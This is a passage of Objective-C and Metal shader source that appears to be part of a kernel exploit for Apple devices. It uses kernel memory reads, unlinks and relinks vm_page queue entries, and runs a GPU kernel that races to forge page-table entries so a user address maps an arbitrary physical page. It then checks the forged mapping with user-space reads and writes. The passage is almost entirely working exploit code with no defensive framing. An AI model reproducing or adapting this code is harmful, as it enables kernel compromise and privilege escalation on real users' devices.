                    @"BYPASS UPT QUEUE_MOVE tag=%s next_mismatch nextVA=0x%llx nextQ=0x%llx",
                    tag, nextVA, nextQ]);
                return NO;
            }
            b = UPTQueueWrite64(nextVA,
                (uint64_t)(uint32_t)(nextQ & 0xffffffffULL) |
                ((uint64_t)prevP << 32));
        }
        ok = a && b;
    }
    if (!ok) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT QUEUE_MOVE tag=%s unlink_fail", tag]);
        return NO;
    }
    // 2) Insert at head.
    if (!KReadU64(headVA, &headQ)) return NO;
    uint32_t curFirstP = (uint32_t)(headQ & 0xffffffffULL);
    uint32_t curLastP = (uint32_t)(headQ >> 32);
    BOOL ins = YES;
    if (curFirstP == headP) {
        ins = UPTQueueWrite64(metaVA,
                  (uint64_t)headP | ((uint64_t)headP << 32)) &&
              UPTQueueWrite64(headVA,
                  (uint64_t)pP | ((uint64_t)pP << 32));
    } else {
        uint64_t firstVA = UPTQueueUnpack(curFirstP);
        uint64_t firstQ = 0;
        if (!firstVA || !KReadU64(firstVA, &firstQ) ||
            (uint32_t)(firstQ >> 32) != headP) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT QUEUE_MOVE tag=%s first_mismatch firstVA=0x%llx firstQ=0x%llx",
                tag, firstVA, firstQ]);
            return NO;
        }
        BOOL a = UPTQueueWrite64(metaVA,
            (uint64_t)curFirstP | ((uint64_t)headP << 32));
        BOOL b = UPTQueueWrite64(firstVA,
            (uint64_t)(uint32_t)(firstQ & 0xffffffffULL) |
            ((uint64_t)pP << 32));
        BOOL c = UPTQueueWrite32(headVA, pP);
        ins = a && b && c;
    }
    uint64_t q0b = 0, hqb = 0;
    KReadU64(metaVA, &q0b);
    KReadU64(headVA, &hqb);
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT QUEUE_MOVE tag=%s done ok=%d ins=%d newq=0x%llx headq=0x%llx oldFirst=0x%x oldLast=0x%x",
        tag, ok ? 1 : 0, ins ? 1 : 0, q0b, hqb, curFirstP, curLastP]);
    return ok && ins;
}

static BOOL UPTFindChurnBlockVAForPA(UPTEnv *env, uint64_t ptPA,
                                     uint64_t *outBlockVA) {
    if (!env || !ptPA || !outBlockVA) return NO;
    if (!env->churnBase || !env->churnSize || !env->churnFaultedBlocks) return NO;
    if (!gProcInfo.valid) return NO;
    const uint64_t step = 32ULL << 20;
    const uint64_t winSize = 64ULL << 30;
    uint64_t base = env->churnBase;
    uint64_t faulted = env->churnFaultedBlocks * step;
    if (faulted > env->churnSize) faulted = env->churnSize;
    uint64_t end = base + faulted;
    if (end < base) return NO;
    uint64_t winStart = base & ~(winSize - 1);
    uint8_t *l1buf = malloc(16384);
    if (!l1buf) return NO;
    BOOL found = NO;
    for (uint64_t w = winStart; w < end && !found; w += winSize) {
        uint64_t l0idx = (w >> 36) & 0x7ffULL;
        uint64_t l0e = 0;
        if (!KReadU64(gProcInfo.rootVA + l0idx * 8, &l0e)) break;
        if ((l0e & 3ULL) != 3ULL) continue;
        uint64_t l1PA = l0e & kUPTPAMask;
        if (!l1PA || !UPTManagedPA(l1PA)) continue;
        if (!KReadBytes(l1PA + gProcInfo.delta, l1buf, 16384)) continue;
        for (int j = 0; j < 2048; ++j) {
            uint64_t e = 0;
            memcpy(&e, l1buf + (size_t)j * 8, 8);
            if ((e & 3ULL) != 3ULL) continue;
            uint64_t tablePA = e & kUPTPAMask;
            if (tablePA != ptPA) continue;
            uint64_t blockVA = w + (uint64_t)j * step;
            if (blockVA < base || blockVA >= end) continue;
            *outBlockVA = blockVA;
            found = YES;
            break;
        }
    }
    free(l1buf);
    return found;
}

static void UPTVerifyInjectedPTE(UPTEnv *env, const char *tag, int b, int k,
                                 uint64_t blockVA, uint64_t pte) {
    const uint64_t step = 32ULL << 20;
    if (!env || !env->markerValid || !UPTIsMarkerPTE(env, pte)) return;
    uint64_t block = blockVA & ~(step - 1);
    uint64_t mva = block + 2047ULL * env->pageSize;
    env->injectBuf = b;
    env->injectPage = k;
    env->injectPTE = pte;
    env->injectVA = mva;
    BypassPteWalk ww = WalkUserVA(mva);
    BOOL walkOk = ww.ok &&
        ww.pa == (env->markerPA & kUPTPAMask) &&
        UPTIsMarkerPTE(env, ww.leaf);
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT PTE_INJECT_VERIFY tag=%s buf=%d page=%d markerPA=0x%llx va=0x%llx pte=0x%llx walkOk=%d leaf=0x%llx walkPA=0x%llx",
        tag, b, k, env->markerPA, mva, pte, walkOk ? 1 : 0,
        ww.ok ? ww.leaf : 0, ww.ok ? ww.pa : 0]);
    if (!walkOk) return;
    uint64_t ur = *(volatile uint64_t *)(uintptr_t)mva;
    BOOL rmatch = ur == env->markerMagic;
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT PTE_USER_READ tag=%s va=0x%llx value=0x%llx expect=0x%llx match=%d",
        tag, mva, ur, env->markerMagic, rmatch ? 1 : 0]);
    if (!rmatch) return;
    uint64_t nv = env->markerMagic ^ 0x1111222233334444ULL;
    *(volatile uint64_t *)(uintptr_t)mva = nv;
    uint64_t check = 0;
    BOOL kr = KReadU64(env->markerPA + gProcInfo.delta, &check);
    BOOL wmatch = kr && check == nv;
    *(volatile uint64_t *)(uintptr_t)mva = env->markerMagic;
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT PTE_USER_WRITE tag=%s va=0x%llx wrote=0x%llx kread=0x%llx match=%d",
        tag, mva, nv, check, wmatch ? 1 : 0]);
    if (wmatch) {
        env->userProof = YES;
        env->ptWriteLanded = YES;
    }
}

static BOOL UPTResolveInjected(UPTEnv *env, const char *tag) {
    if (!env || !env->pteInjected || !env->markerValid) return NO;
    if (env->injectBuf < 0 || env->injectBuf >= env->nbuf ||
        env->injectPage < 0 || env->injectPage >= UPT_NPAGES) return NO;
    uint64_t blockVA = 0;
    uint64_t ptPA = env->bufs[env->injectBuf].pa[env->injectPage];
    if (!UPTFindChurnBlockVAForPA(env, ptPA, &blockVA)) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT PTE_INJECT_NOVA tag=%s buf=%d page=%d pa=0x%llx",
            tag, env->injectBuf, env->injectPage, ptPA]);
        return NO;
    }
    uint64_t pte = 0;
    KReadU64(env->bufs[env->injectBuf].alias[env->injectPage] + 2047ULL * 8,
             &pte);
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT PTE_INJECT_FOUND tag=%s buf=%d page=%d pa=0x%llx blockVA=0x%llx pte=0x%llx",
        tag, env->injectBuf, env->injectPage, ptPA, blockVA, pte]);
    UPTVerifyInjectedPTE(env, tag, env->injectBuf, env->injectPage, blockVA, pte);
    return env->userProof;
}

static BOOL UPTGPUWrite64(UPTEnv *env, int b, int k, size_t byteOff,
                          uint64_t value) {
    if (!env || b < 0 || b >= env->nbuf) return NO;
    uint64_t *w = (uint64_t *)env->writer.contents;
    w[0] = value;
    NSString *err = GPUCopyPooled(env->queue, env->writer, 0, env->bufs[b].buf,
                                  (size_t)k * env->pageSize + byteOff, 8, NULL);
    if (err) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT GPU_WRITE64_ERR buf=%d page=%d off=%zu err=%@",
            b, k, byteOff, err]);
        return NO;
    }
    return YES;
}

static const char *kUPTSprayShader =
    "#include <metal_stdlib>\n"
    "#include <metal_atomic>\n"
    "using namespace metal;\n"
    "struct UPTSprayParams {\n"
    "    uint64_t markerPA;\n"
    "    uint64_t selfPA;\n"
    "    uint64_t minPA;\n"
    "    uint64_t maxPA;\n"
    "    uint32_t stop;\n"
    "    uint32_t iters;\n"
    "    uint32_t ready;\n"
    "    uint32_t delayIters;\n"
    "    uint32_t targetOnly;\n"
    "    uint32_t targetIndex;\n"
    "    uint32_t targetBuf;\n"
    "    uint32_t go;\n"
    "};\n"
    "kernel void upt_pte_spray(device uint64_t *b0 [[buffer(0)]],\n"
    "                          device uint64_t *b1 [[buffer(1)]],\n"
    "                          device uint64_t *b2 [[buffer(2)]],\n"
    "                          device uint64_t *b3 [[buffer(3)]],\n"
    "                          device uint64_t *b4 [[buffer(4)]],\n"
    "                          device uint64_t *b5 [[buffer(5)]],\n"
    "                          device uint64_t *b6 [[buffer(6)]],\n"
    "                          device uint64_t *b7 [[buffer(7)]],\n"
    "                          device UPTSprayParams *params [[buffer(8)]],\n"
    "                          device uint32_t *hits [[buffer(9)]],\n"
    "                          device uint64_t *dataWords [[buffer(10)]],\n"
    "                          uint tid [[thread_position_in_grid]])\n"
    "{\n"
    "    const uint64_t kPAMask = 0x0000ffffffffc000ULL;\n"
    "    uint bi = tid >> 5;\n"
    "    uint pi = tid & 31u;\n"
    "    device uint64_t *base = b0;\n"
    "    if (bi == 1) base = b1;\n"
    "    else if (bi == 2) base = b2;\n"
    "    else if (bi == 3) base = b3;\n"
    "    else if (bi == 4) base = b4;\n"
    "    else if (bi == 5) base = b5;\n"
    "    else if (bi == 6) base = b6;\n"
    "    else if (bi == 7) base = b7;\n"
    "    device uint64_t *p = base + (uint64_t)pi * 2048ULL;\n"
    "    volatile device uint64_t *vp = (volatile device uint64_t *)p;\n"
    "    volatile device UPTSprayParams *vpar = (volatile device UPTSprayParams *)params;\n"
    "    if (vpar->targetOnly != 0u && (bi != (vpar->targetBuf & 7u) || pi != (vpar->targetIndex & 31u))) return;\n"
    "    device atomic_uint *aready = (device atomic_uint *)((device uint32_t *)params + 10);\n"
    "    device atomic_uint *ahitSelf = (device atomic_uint *)(hits + bi * 32u + pi);\n"
    "    if (tid == 0u) atomic_store_explicit(aready, 1u, memory_order_relaxed);\n"
    "    volatile uint32_t spin = tid + 1u;\n"
    "    device atomic_uint *a0 = (device atomic_uint *)vp;\n"
    "    device atomic_uint *a47 = (device atomic_uint *)(vp + 2047);\n"
    "    uint64_t warmProbe = (uint64_t)atomic_load_explicit(a0, memory_order_relaxed) |\n"
    "        ((uint64_t)atomic_load_explicit(a0 + 1, memory_order_relaxed) << 32);\n"
    "    if (warmProbe == 0x12345678ULL && vpar->stop == 0u) atomic_store_explicit(aready, 0xfffffffdu, memory_order_relaxed);\n"
    "    while (vpar->go == 0u && vpar->stop == 0u) {\n"
    "        spin = spin * 1664525u + 1013904223u;\n"
    "    }\n"
    "    if (vpar->stop != 0u) return;\n"
    "    uint dly = vpar->delayIters;\n"
    "    for (uint d = 0u; d < dly; ++d) {\n"
    "        spin = spin * 1664525u + 1013904223u;\n"
    "    }\n"
    "    if (spin == 0x12345678u) vpar->stop = 0xffffffffu;\n"
    "    if (vpar->targetOnly != 0u) {\n"
    "        uint64_t markerPTE = (vpar->markerPA & kPAMask) | 0x0060000000000f5fULL;\n"
    "        uint64_t selfPTE = 0ULL;\n"
    "        if (vpar->selfPA != 0ULL) selfPTE = (vpar->selfPA & kPAMask) | 0x0060000000000f5fULL;\n"
    "        uint32_t mlo = (uint32_t)markerPTE;\n"
    "        uint32_t mhi = (uint32_t)(markerPTE >> 32);\n"
    "        uint32_t slo = (uint32_t)selfPTE;\n"
    "        uint32_t shi = (uint32_t)(selfPTE >> 32);\n"
    "        device atomic_uint *a46 = (device atomic_uint *)(vp + 2046);\n"
    "        atomic_store_explicit(ahitSelf, 1u, memory_order_relaxed);\n"
    "        while (vpar->stop == 0u) {\n"
    "            atomic_store_explicit(a47, mlo, memory_order_relaxed);\n"
    "            atomic_store_explicit(a47 + 1, mhi, memory_order_relaxed);\n"
    "            if (selfPTE != 0ULL) {\n"
    "                atomic_store_explicit(a46, slo, memory_order_relaxed);\n"
    "                atomic_store_explicit(a46 + 1, shi, memory_order_relaxed);\n"
    "            }\n"
    "        }\n"
    "        return;\n"
    "    }\n"
    "    uint iters = vpar->iters;\n"
    "    const uint64_t kBenign = 0xCAFEF00DDEADBEEFULL;\n"
    "    device uint32_t *pp = (device uint32_t *)params;\n"
    "    device atomic_uint *apstop = (device atomic_uint *)(pp + 8);\n"
    "    device atomic_uint *apton = (device atomic_uint *)(pp + 12);\n"
    "    device atomic_uint *aptidx = (device atomic_uint *)(pp + 13);\n"
    "    device atomic_uint *aptbuf = (device atomic_uint *)(pp + 14);\n"
    "    for (uint i = 0; i < iters; ++i) {\n"
    "        if (atomic_load_explicit(apstop, memory_order_relaxed) != 0u) return;\n"
    "        if (atomic_load_explicit(apton, memory_order_relaxed) != 0u &&\n"
    "            bi == (atomic_load_explicit(aptbuf, memory_order_relaxed) & 7u) &&\n"
    "            pi == (atomic_load_explicit(aptidx, memory_order_relaxed) & 31u)) {\n"
    "            uint64_t markerPTE = (vpar->markerPA & kPAMask) | 0x0060000000000f5fULL;\n"
    "            uint64_t selfPTE = 0ULL;\n"
    "            if (vpar->selfPA != 0ULL) selfPTE = (vpar->selfPA & kPAMask) | 0x0060000000000f5fULL;\n"
    "            uint32_t mlo = (uint32_t)markerPTE;\n"
    "            uint32_t mhi = (uint32_t)(markerPTE >> 32);\n"
    "            uint32_t slo = (uint32_t)selfPTE;\n"
    "            uint32_t shi = (uint32_t)(selfPTE >> 32);\n"
    "            device atomic_uint *a46 = (device atomic_uint *)(vp + 2046);\n"
    "            device atomic_uint *ahits = (device atomic_uint *)(hits + bi * 32u + pi);\n"
    "            atomic_store_explicit(ahits, 1u, memory_order_relaxed);\n"
    "            while (atomic_load_explicit(apstop, memory_order_relaxed) == 0u) {\n"
    "                atomic_store_explicit(a47, mlo, memory_order_relaxed);\n"
    "                atomic_store_explicit(a47 + 1, mhi, memory_order_relaxed);\n"
    "                if (selfPTE != 0ULL) {\n"
    "                    atomic_store_explicit(a46, slo, memory_order_relaxed);\n"
    "                    atomic_store_explicit(a46 + 1, shi, memory_order_relaxed);\n"
    "                }\n"
    "            }\n"
    "            return;\n"
    "        }\n"
    "        uint64_t e0 = (uint64_t)atomic_load_explicit(a0, memory_order_relaxed) |\n"
    "            ((uint64_t)atomic_load_explicit(a0 + 1, memory_order_relaxed) << 32);\n"
    "        if ((e0 >> 32) == 0xCAFEF00DULL) {\n"
    "            /* page is still our own data: keep GPU stores in flight */\n"
    "            atomic_store_explicit(a47, (uint32_t)kBenign, memory_order_relaxed);\n"
    "            atomic_store_explicit(a47 + 1, (uint32_t)(kBenign >> 32), memory_order_relaxed);\n"
    "            continue;\n"
    "        }\n"
    "        if ((e0 & 3ULL) == 3ULL &&\n"
    "            (e0 & 0x40ULL) != 0ULL &&\n"
    "            (e0 & 0x80ULL) == 0ULL &&\n"
    "            (e0 & 0x800ULL) != 0ULL &&\n"
    "            (e0 & 0x0060000000000000ULL) == 0x0060000000000000ULL) {\n"
    "            uint64_t pa = e0 & kPAMask;\n"
    "            if (pa >= vpar->minPA && pa < vpar->maxPA) {\n"
    "                uint64_t e47 = (uint64_t)atomic_load_explicit(a47, memory_order_relaxed) |\n"
    "                    ((uint64_t)atomic_load_explicit(a47 + 1, memory_order_relaxed) << 32);\n"
    "                if (vp[1] == 0ULL && vp[2] == 0ULL &&\n"
    "                    (e47 == 0ULL || e47 == kBenign)) {\n"
    "                    uint64_t pte = (vpar->markerPA & kPAMask) |\n"
    "                                   (e0 & 0x31cULL) |\n"
    "                                   0x0060000000000c43ULL;\n"
    "                    uint32_t plo = (uint32_t)pte;\n"
    "                    uint32_t phi = (uint32_t)(pte >> 32);\n"
    "                    atomic_store_explicit(a47, plo, memory_order_relaxed);\n"
    "                    atomic_store_explicit(a47 + 1, phi, memory_order_relaxed);\n"
    "                    atomic_store_explicit(a47, plo, memory_order_relaxed);\n"
    "                    atomic_store_explicit(a47 + 1, phi, memory_order_relaxed);\n"
    "                    hits[bi * 32u + pi] = 1u;\n"
    "                    break;\n"
    "                }\n"
    "            }\n"
    "        } else if ((e0 >> 60) == 0xDULL) {\n"
    "            dataWords[bi * 32u + pi] = e0;\n"
    "            hits[bi * 32u + pi] = 2u;\n"
    "            break;\n"
    "        }\n"
    "    }\n"
    "}\n";

static BOOL UPTSetupSharedFile(UPTEnv *env) {
    const char *tmp = getenv("TMPDIR");
    if (!tmp || !tmp[0]) tmp = "/tmp";
    char path[512];
    snprintf(path, sizeof(path), "%s/upt_shared_%d.bin", tmp, (int)getpid());
    unlink(path);
    int fd = open(path, O_RDWR | O_CREAT | O_TRUNC, 0600);
    if (fd < 0) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT SHARED_PAGE open failed errno=%d", errno]);
        return NO;
    }
    unlink(path);
    if (ftruncate(fd, (off_t)env->pageSize) != 0) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT SHARED_PAGE ftruncate failed errno=%d", errno]);
        close(fd);
        return NO;
    }
    uint8_t *p = mmap(NULL, env->pageSize, PROT_READ | PROT_WRITE,
                      MAP_SHARED, fd, 0);
    if (p == MAP_FAILED) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT SHARED_PAGE mmap failed errno=%d", errno]);
        close(fd);
        return NO;
    }
    memset(p, 0x5A, env->pageSize);
    env->sharedFd = fd;
    env->sharedBase = p;
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT SHARED_PAGE fd=%d base=%p size=%zu", fd, p,
        env->pageSize]);
    return YES;
}

static BOOL UPTSetupSpray(UPTEnv *env, id<MTLDevice> device) {
    env->markerBase = NULL;
    int mrc = -1, merr = 0;
    BypassPteWalk mw = {0};
    for (int attempt = 0; attempt < 32 && !env->markerValid; ++attempt) {
        void *mp = mmap(NULL, env->pageSize, PROT_READ | PROT_WRITE,
                        MAP_PRIVATE | MAP_ANON, -1, 0);
        if (mp == MAP_FAILED) {
            merr = errno;
            continue;
        }
        uint8_t *mb = (uint8_t *)mp;
        for (size_t i = 0; i < env->pageSize / 8; ++i)
            ((uint64_t *)mb)[i] = kUPTMarkerMagic;
        errno = 0;
        mrc = mlock(mb, env->pageSize);
        merr = errno;
        memset(&mw, 0, sizeof(mw));
        mw = WalkUserVA((uint64_t)(uintptr_t)mb);
        if (mw.ok && UPTManagedPA(mw.pa)) {
            env->markerBase = mb;
            env->markerPA = mw.pa;
            env->markerMagic = kUPTMarkerMagic;
            env->markerValid = YES;
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT MARKER okay attempt=%d base=%p mlock=%d errno=%d pa=0x%llx",
                attempt, mb, mrc, merr, mw.pa]);
            break;
        }
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT MARKER_MISS attempt=%d base=%p mlock=%d errno=%d walk=%d pa=0x%llx managed=%d",
            attempt, mb, mrc, merr, mw.ok ? 1 : 0, mw.pa,
            mw.ok ? (UPTManagedPA(mw.pa) ? 1 : 0) : 0]);
        munlock(mb, env->pageSize);
        munmap(mb, env->pageSize);
    }
    if (!env->markerBase) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT MARKER mmap failed errno=%d", merr]);
    }
    NSError *err = nil;
    NSString *src = [NSString stringWithUTF8String:kUPTSprayShader];
    id<MTLLibrary> lib = [device newLibraryWithSource:src options:nil error:&err];
    if (!lib) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT SPRAY_COMPILE_FAIL err=%@",
            err.localizedDescription ?: @"(none)"]);
        return NO;
    }
    id<MTLFunction> fn = [lib newFunctionWithName:@"upt_pte_spray"];
    if (!fn) {
        BypassLog(@"BYPASS UPT SPRAY_FUNCTION_MISSING");
        return NO;
    }
    NSError *perr = nil;
    id<MTLComputePipelineState> pso =
        [device newComputePipelineStateWithFunction:fn error:&perr];
    if (!pso) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT SPRAY_PIPELINE_FAIL err=%@",
            perr.localizedDescription ?: @"(none)"]);
        return NO;
    }
    env->sprayPSO = pso;
    env->sprayParams = [device newBufferWithLength:sizeof(UPTSprayParams)
                                           options:MTLResourceStorageModeShared];
    if (!env->sprayParams) {
        BypassLog(@"BYPASS UPT SPRAY_PARAMS_ALLOC_FAIL");
        return NO;
    }
    env->sprayHits = [device newBufferWithLength:
        (NSUInteger)UPT_NBUF * UPT_NPAGES * sizeof(uint32_t)
                                         options:MTLResourceStorageModeShared];
    if (!env->sprayHits) {
        BypassLog(@"BYPASS UPT SPRAY_HITS_ALLOC_FAIL");
        return NO;
    }
    memset(env->sprayHits.contents, 0,
           (size_t)UPT_NBUF * UPT_NPAGES * sizeof(uint32_t));
    env->sprayDataWords = [device newBufferWithLength:
        (NSUInteger)UPT_NBUF * UPT_NPAGES * sizeof(uint64_t)
                                           options:MTLResourceStorageModeShared];
    if (!env->sprayDataWords) {
        BypassLog(@"BYPASS UPT SPRAY_DATA_ALLOC_FAIL");
        return NO;
    }
    memset(env->sprayDataWords.contents, 0,
           (size_t)UPT_NBUF * UPT_NPAGES * sizeof(uint64_t));
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT SPRAY_SETUP pso=1 markerPA=0x%llx minPA=0x%llx maxPA=0x%llx",
        env->markerPA, (uint64_t)gVM.firstPnum << 14,
        (uint64_t)(gVM.firstPnum + gVM.count) << 14]);
    return YES;
}

static id<MTLCommandBuffer> UPTCommitSpray(UPTEnv *env, uint32_t iters,
                                           uint32_t delayIters,
                                           uint64_t *startNs) {
    if (!env->sprayPSO || !env->sprayParams || !env->markerValid ||
        env->nbuf != UPT_NBUF) return nil;
    UPTSprayParams *sp = (UPTSprayParams *)env->sprayParams.contents;
    sp->markerPA = env->markerPA;
    sp->selfPA = gUPTSpraySelfPA;
    sp->minPA = (uint64_t)gVM.firstPnum << 14;
    sp->maxPA = (uint64_t)(gVM.firstPnum + gVM.count) << 14;
    sp->stop = 0;
    sp->iters = iters;
    sp->ready = 0;
    sp->delayIters = delayIters;
    sp->targetOnly = gUPTSprayTargetOnly;
    sp->targetIndex = gUPTSprayTargetIndex;
    sp->targetBuf = gUPTSprayTargetBuf;
    sp->go = gUPTSprayGo;
    __sync_synchronize();
    @try {
        id<MTLCommandBuffer> cb = nil;
        if (gUPTNoRetainRefs) {
            MTLCommandBufferDescriptor *desc =
                [[MTLCommandBufferDescriptor alloc] init];
            desc.retainedReferences = NO;
            cb = [env->queue commandBufferWithDescriptor:desc];
        } else {
            cb = [env->queue commandBuffer];
        }
        if (!cb) return nil;
        if (gUPTWaitEvent) {
            [cb encodeWaitForEvent:gUPTWaitEvent value:gUPTWaitVal];
        }
        id<MTLComputeCommandEncoder> ce = [cb computeCommandEncoder];
        if (!ce) return nil;
        [ce setComputePipelineState:env->sprayPSO];
        for (int i = 0; i < UPT_NBUF; ++i) {
            id<MTLBuffer> bindBuf = env->selftestActive ? env->selftestBuf
                                                        : env->bufs[i].buf;
            [ce setBuffer:bindBuf offset:0 atIndex:(NSUInteger)i];
        }
        [ce setBuffer:env->sprayParams offset:0 atIndex:(NSUInteger)UPT_NBUF];
        [ce setBuffer:env->sprayHits offset:0 atIndex:(NSUInteger)(UPT_NBUF + 1)];
        [ce setBuffer:env->sprayDataWords offset:0 atIndex:(NSUInteger)(UPT_NBUF + 2)];
        [ce dispatchThreadgroups:MTLSizeMake(1, 1, 1)
           threadsPerThreadgroup:MTLSizeMake(256, 1, 1)];
        [ce endEncoding];
        if (startNs) *startNs = NowNs();
        [cb commit];
        return cb;
    } @catch (NSException *ex) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT SPRAY_COMMIT_EXCEPTION %@", ex.reason]);
        return nil;
    }
}

static void UPTFinishSpray(UPTEnv *env, id<MTLCommandBuffer> cb, int cycle,
                           uint64_t startNs) {
    if (env->sprayParams) {
        UPTSprayParams *sp = (UPTSprayParams *)env->sprayParams.contents;
        sp->stop = 1;
        __sync_synchronize();
    }
    if (!cb) return;
    [cb waitUntilCompleted];
    uint64_t elapsedMs = startNs ? (NowNs() - startNs) / 1000000ULL : 0;
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT SPRAY_DONE cycle=%d status=%ld err=%@ elapsed_ms=%llu",
        cycle, (long)cb.status, cb.error.localizedDescription ?: @"(none)",
        (unsigned long long)elapsedMs]);
}

typedef struct {
    int ioplWired;
    int kernelWired;
    int active;
    int inactive;
    int comp;
    int freeQ;
    int pageout;
    int other;
    int sampleBuf;
    int samplePage;
    uint64_t samplePA;
    int sampleQs;
} UPTStateScan;

static UPTStateScan UPTScanStates(UPTEnv *env, const char *tag, int chunk,
                                  BOOL logTransitions) {
    UPTStateScan s;
    memset(&s, 0, sizeof(s));
    s.sampleBuf = -1;
    s.samplePage = -1;
    for (int b = 0; b < env->nbuf; ++b) {
        UPTBuf *bb = &env->bufs[b];
        for (int k = 0; k < UPT_NPAGES; ++k) {
            if (!bb->havePT[k]) continue;
            BypassVMPage v = ReadVMPage(bb->pa[k]);
            if (!v.ok) continue;
            uint16_t wire = 0;
            memcpy(&wire, v.raw + 0x28, 2);
            int qs = v.raw[0x2a] & 0x0f;
            BOOL interesting = NO;
            if (qs == 14) {
                s.ioplWired++;
            } else if (wire > 0 || qs == 1) {
                s.kernelWired++;
                interesting = YES;
            } else if (qs == 2) {
                s.comp++;
                interesting = YES;
            } else if (qs == 3 || qs == 4) {
                s.freeQ++;
                interesting = YES;
            } else if (qs == 9 || qs == 10) {
                s.active++;
            } else if (qs == 11 || qs == 12 || qs == 13) {
                s.inactive++;
            } else if (qs == 7) {
                s.pageout++;
                interesting = YES;
            } else {
                s.other++;
            }
            if (env->markerValid && !env->pteInjected &&
                (wire > 0 || qs == 1)) {
                uint64_t m = 0;
                if (KReadU64(bb->alias[k] + 2047ULL * 8, &m) &&
                    UPTIsMarkerPTE(env, m)) {
                    env->pteInjected = YES;
                    env->injectBuf = b;
                    env->injectPage = k;
                    env->injectPTE = m;
                    bb->ptFound = YES;
                    bb->ptPage = k;
                    BypassLog([NSString stringWithFormat:
                        @"BYPASS UPT RACE_MARKER tag=%s chunk=%d buf=%d page=%d pa=0x%llx qs=%d wire=%u pte=0x%llx markerPA=0x%llx",
                        tag, chunk, b, k, bb->pa[k], qs, wire, m,
                        env->markerPA]);
                }
            }
            BOOL wasKnown = bb->haveState[k];
            BOOL changed = !wasKnown || qs != bb->lastQs[k] ||
                (int)wire != bb->lastWire[k];
            if (changed) {
                if (logTransitions &&
                    (interesting || k == 0 || wasKnown)) {
                    BypassLog([NSString stringWithFormat:
                        @"BYPASS UPT STATE tag=%s chunk=%d buf=%d page=%d pa=0x%llx qs=%d wire=%u fl=0x%x",
                        tag, chunk, b, k, bb->pa[k], qs, wire, v.raw[0x2b]]);
                }
                if (logTransitions &&
                    (interesting || (b == 0 && k == 0 && changed))) {
                    UPTDumpVMPage(tag, "state", bb->pa[k]);
                    if (interesting) {
                        LogUWirePage(tag, "state", bb->pa[k]);
                    }
                }
                bb->haveState[k] = YES;
                bb->lastQs[k] = qs;
                bb->lastWire[k] = (int)wire;
            }
            if (interesting && s.sampleBuf < 0) {
                s.sampleBuf = b;
                s.samplePage = k;
                s.samplePA = bb->pa[k];
                s.sampleQs = qs;
            }
        }
    }
    return s;
}

static void UPTVmStats(uint32_t *freeCount, uint32_t *comp) {
    *freeCount = 0;
    *comp = 0;
    vm_statistics64_data_t st;
    memset(&st, 0, sizeof(st));
    mach_msg_type_number_t cnt = HOST_VM_INFO64_COUNT;
    if (host_statistics64(mach_host_self(), HOST_VM_INFO64,
                          (host_info64_t)&st, &cnt) == KERN_SUCCESS) {
        *freeCount = st.free_count;
        *comp = st.compressor_page_count;
    }
}

// Scan the sparse churn mapping's page-table hierarchy for a leaf table page.
static void UPTQuerySysMem(uint64_t *sysFreeOut, int *msLevelOut,
                         int *vmPressOut) {
    uint64_t v64 = 0;
    size_t len = sizeof(v64);
    BOOL freeOk = NO;
    if (sysctlbyname("vm.page_free_count", &v64, &len, NULL, 0) == 0) {
        freeOk = YES;
    } else {
        uint32_t v32 = 0;
        len = sizeof(v32);
        if (sysctlbyname("vm.page_free_count", &v32, &len, NULL, 0) == 0) {
            v64 = v32;
            freeOk = YES;
        }
    }
    int msLevel = -1;
    len = sizeof(msLevel);
    if (sysctlbyname("kern.memorystatus_level", &msLevel, &len, NULL, 0) != 0)
        msLevel = -1;
    int vmPress = -1;
    len = sizeof(vmPress);
    if (sysctlbyname("kern.memorystatus_vm_pressure_level", &vmPress, &len,
                     NULL, 0) != 0)
        vmPress = -1;
    if (sysFreeOut) *sysFreeOut = freeOk ? v64 : 0;
    if (msLevelOut) *msLevelOut = msLevel;
    if (vmPressOut) *vmPressOut = vmPress;
}

// Cheap metadata-only sample of tracked vm_page structs (no data alias reads
// so sampling does not disturb page reclaim).
static void UPTSampleTrackedState(UPTEnv *env, const char *tag, int chunk,
                                  int stride,
                                  int *ioplOut, int *kwOut, int *compOut,
                                  int *freeOut, int *activeOut,
                                  int *inactiveOut, int *pageoutOut,
                                  int *otherOut, int *sampleBuf,
                                  int *samplePage, int *sampleQs,
                                  uint64_t *samplePA) {
    int iopl = 0, kw = 0, comp = 0, freeQ = 0, active = 0, inactive = 0;
    int pageout = 0, other = 0;
    int sb = -1, sp = -1, sqs = -1;
    uint64_t spa = 0;
    int total = env->nbuf * UPT_NPAGES;
    if (stride < 1) stride = 1;
    for (int idx = 0; idx < total; idx += stride) {
        int b = idx / UPT_NPAGES;
        int k = idx % UPT_NPAGES;
        UPTBuf *bb = &env->bufs[b];
        if (!bb->havePT[k] || !bb->managed[k]) continue;
        uint64_t stateWord = 0;
        uint32_t pnum = (uint32_t)(bb->pa[k] >> 14);
        if (gVM.valid && pnum >= gVM.firstPnum &&
            (uint64_t)(pnum - gVM.firstPnum) < (uint64_t)gVM.count) {
            uint64_t metaVA = gVM.pagesPtr +
                (uint64_t)(pnum - gVM.firstPnum) * 0x40ULL + 0x28ULL;
            if (!KReadU64(metaVA, &stateWord)) continue;
        } else {
            continue;
        }
        uint16_t wire = (uint16_t)(stateWord & 0xffffULL);
        int qs = (int)((stateWord >> 16) & 0x0fULL);
        if (qs == 14) ++iopl;
        else if (wire > 0 || qs == 1) ++kw;
        else if (qs == 2) ++comp;
